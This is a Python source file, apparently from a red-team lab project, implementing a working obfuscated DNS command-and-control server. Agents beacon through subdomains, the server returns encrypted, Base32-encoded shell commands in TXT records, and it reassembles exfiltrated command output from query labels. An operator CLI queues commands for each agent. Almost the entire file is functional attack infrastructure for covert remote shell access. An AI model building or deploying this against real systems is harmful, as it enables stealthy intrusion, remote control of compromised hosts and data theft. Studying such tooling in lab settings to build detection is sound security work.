#!/usr/bin/env python3
"""
Project 05 — Red: Reverse & Bind Shell Techniques
Component: DNS-Based Command Channel (OBFUSCATED variant via SecLabDNSCodec)
"""

import argparse
import queue
import socket
import struct
import threading
import time
from collections import defaultdict
from seclab_codec import SecLabDNSCodec


def _encode_name(name: str) -> bytes:
    parts = name.rstrip('.').split('.')
    out = b''
    for part in parts:
        encoded = part.encode()
        out += bytes([len(encoded)]) + encoded
    out += b'\x00'
    return out


def _decode_name(data: bytes, offset: int):
    labels = []
    visited = set()
    while True:
        if offset in visited:
            raise ValueError("DNS name compression loop")
        visited.add(offset)
        length = data[offset]
        if length == 0:
            offset += 1
            break
        elif (length & 0xC0) == 0xC0:
            ptr = ((length & 0x3F) << 8) | data[offset + 1]
            offset += 2
            label, _ = _decode_name(data, ptr)
            labels.append(label)
            break
        else:
            offset += 1
            labels.append(data[offset:offset + length].decode(errors='replace'))
            offset += length
    return '.'.join(labels), offset


def parse_dns_query(data: bytes):
    if len(data) < 12:
        raise ValueError("Packet too short")
    tid = struct.unpack_from('>H', data, 0)[0]
    flags = struct.unpack_from('>H', data, 2)[0]
    qdcount = struct.unpack_from('>H', data, 4)[0]
    offset = 12
    questions = []
    for _ in range(qdcount):
        qname, offset = _decode_name(data, offset)
        qtype, qclass = struct.unpack_from('>HH', data, offset)
        offset += 4
        questions.append((qname, qtype, qclass))
    return {'id': tid, 'flags': flags, 'questions': questions}


def build_txt_response(query_id: int, qname: str, txt_strings: list[str]) -> bytes:
    flags = 0x8400
    hdr = struct.pack('>HHHHHH', query_id, flags, 1, len(txt_strings), 0, 0)
    q_name_wire = _encode_name(qname)
    question = q_name_wire + struct.pack('>HH', 16, 1)

    answers = b''
    for txt in txt_strings:
        rdata_bytes = txt.encode()
        rdata = bytes([len(rdata_bytes)]) + rdata_bytes
        name_ptr = struct.pack('>H', 0xC000 | 12)
        answers += name_ptr + struct.pack('>HHIH', 16, 1, 30, len(rdata)) + rdata
    return hdr + question + answers


def build_nxdomain_response(query_id: int, qname: str) -> bytes:
    flags = 0x8403
    hdr = struct.pack('>HHHHHH', query_id, flags, 1, 0, 0, 0)
    q_name_wire = _encode_name(qname)
    question = q_name_wire + struct.pack('>HH', 16, 1)
    return hdr + question


class AgentSession:
    def __init__(self, agent_id: str):
        self.agent_id = agent_id
        self.cmd_queue = queue.Queue()
        self.output_chunks = defaultdict(dict)
        self.last_seen = time.time()
        self.lock = threading.Lock()

    def enqueue_command(self, cmd: str):
        self.cmd_queue.put(cmd)

    def next_command(self) -> str | None:
        try:
            return self.cmd_queue.get_nowait()
        except queue.Empty:
            return None

    def ingest_output_chunk(self, seq: int, idx: int, total: int, chunk: str):
        with self.lock:
            self.output_chunks[seq][idx] = chunk
            if len(self.output_chunks[seq]) == total:
                result = ''.join(self.output_chunks[seq][i] for i in range(total))
                del self.output_chunks[seq]
                return result
        return None


class DNSCommandServer:
    BEACON_LABEL = 'beacon'
    OUTPUT_LABEL = 'out'

    def __init__(self, domain: str, bind_ip: str, port: int = 53):
        self.domain = domain.lower().rstrip('.')
        self.bind_ip = bind_ip
        self.port = port
        self.sessions: dict[str, AgentSession] = {}
        self.sess_lock = threading.Lock()
        self.codec = SecLabDNSCodec(base_domain=self.domain, log_file="dns_metrics.csv")
        self._sock = None
        self._running = False

    def _get_or_create_session(self, agent_id: str) -> AgentSession:
        with self.sess_lock:
            if agent_id not in self.sessions:
                self.sessions[agent_id] = AgentSession(agent_id)
                print(f"[+] New agent registered: {agent_id}")
            sess = self.sessions[agent_id]
            sess.last_seen = time.time()
            return sess

    def send_command(self, agent_id: str, cmd: str):
        sess = self._get_or_create_session(agent_id)
        sess.enqueue_command(cmd)
        print(f"[>] Queued command for {agent_id!r}: {cmd!r}")

    def _handle_query(self, data: bytes, addr: tuple):
        try:
            pkt = parse_dns_query(data)
        except Exception as e:
            print(f"[!] Malformed query from {addr}: {e}")
            return None

        for qname, qtype, _ in pkt['questions']:
            response = self._route(pkt['id'], qname.lower(), qtype)
            if response:
                return response

        return build_nxdomain_response(
            pkt['id'],
            pkt['questions'][0][0] if pkt['questions'] else '.',
        )

    def _route(self, query_id: int, qname: str, qtype: int) -> bytes | None:
        suffix = '.' + self.domain
        if not qname.endswith(suffix):
            return None

        sub = qname[: -len(suffix)]
        labels = sub.split('.')

        if len(labels) == 2 and labels[1] == self.BEACON_LABEL:
            agent_id = labels[0]
            return self._handle_beacon(query_id, qname, agent_id)

        if len(labels) >= 6 and labels[4] == self.OUTPUT_LABEL:
            try:
                seq = int(labels[0])
                idx = int(labels[1])
                total = int(labels[2])
                chunk = labels[3]
                agent_id = labels[5]
            except (ValueError, IndexError):
                return build_nxdomain_response(query_id, qname)
            return self._handle_output_chunk(
                query_id, qname, agent_id, seq, idx, total, chunk
            )

        return None

    def _handle_beacon(self, query_id: int, qname: str, agent_id: str) -> bytes:
        sess = self._get_or_create_session(agent_id)
        cmd = sess.next_command()
        if cmd is None:
            response_txt = "NOP"
        else:
            # Encrypt & Base32-encode the shell command before sending in TXT record
            response_txt = self.codec.encode(cmd).decode("ascii")
            print(f"[→] Dispatching obfuscated cmd to {agent_id!r}: {cmd!r}")
        return build_txt_response(query_id, qname, [response_txt])

    def _handle_output_chunk(
        self,
        query_id: int,
        qname: str,
        agent_id: str,
        seq: int,
        idx: int,
        total: int,
        chunk: str,
    ) -> bytes:
        sess = self._get_or_create_session(agent_id)
        encoded_output = sess.ingest_output_chunk(seq, idx, total, chunk)
        if encoded_output is not None:
            try:
                output = self.codec.decode(encoded_output).decode("utf-8", errors="replace")
            except Exception as e:
                output = f"[!] Failed to decode obfuscated output: {e}"
            print(f"\n{'='*60}")
            print(f"[OUTPUT] agent={agent_id}  seq={seq}")
            print(output)
            print('=' * 60 + '\n')
        return build_txt_response(query_id, qname, ["ACK"])

    def start(self):
        self._sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self._sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self._sock.bind((self.bind_ip, self.port))
        self._running = True
        print(f"[*] Obfuscated DNS C2 server listening on {self.bind_ip}:{self.port}")
        print(f"[*] Domain: {self.domain}")

        t = threading.Thread(target=self._recv_loop, daemon=True)
        t.start()

    def _recv_loop(self):
        while self._running:
            try:
                data, addr = self._sock.recvfrom(512)
                resp = self._handle_query(data, addr)
                if resp:
                    self._sock.sendto(resp, addr)
            except Exception as e:
                if self._running:
                    print(f"[!] recv error: {e}")

    def stop(self):
        self._running = False
        if self._sock:
            self._sock.close()


def operator_cli(server: DNSCommandServer):
    print("\nOperator CLI ready (Obfuscated Mode). Commands:")
    print("  list                   — show connected agents")
    print("  cmd <agent_id> <cmd>   — send a shell command")
    print("  quit                   — shut down\n")

    while True:
        try:
            line = input("dns-c2-obf> ").strip()
        except (EOFError, KeyboardInterrupt):
            break

        if not line:
            continue

        if line == 'list':
            with server.sess_lock:
                if not server.sessions:
                    print("  (no agents yet)")
                for aid, sess in server.sessions.items():
                    age = int(time.time() - sess.last_seen)
                    print(f"  {aid}  last_seen={age}s ago")

        elif line.startswith('cmd '):
            parts = line.split(' ', 2)
            if len(parts) < 3:
                print("Usage: cmd <agent_id> <command>")
                continue
            server.send_command(parts[1], parts[2])

        elif line == 'quit':
            break
        else:
            print("Unknown command.")

    server.stop()


if __name__ == '__main__':
    parser = argparse.ArgumentParser(
        description='DNS C2 Server — Project 05 (Obfuscated via SecLabDNSCodec)'
    )
    parser.add_argument('--domain', default='shell.lab', help='Authoritative domain')
    parser.add_argument('--iface', required=True, help='Lab interface IP to bind to')
    parser.add_argument('--port', type=int, default=53, help='UDP port (default: 53)')
    args = parser.parse_args()

    srv = DNSCommandServer(domain=args.domain, bind_ip=args.iface, port=args.port)
    srv.start()
    operator_cli(srv)
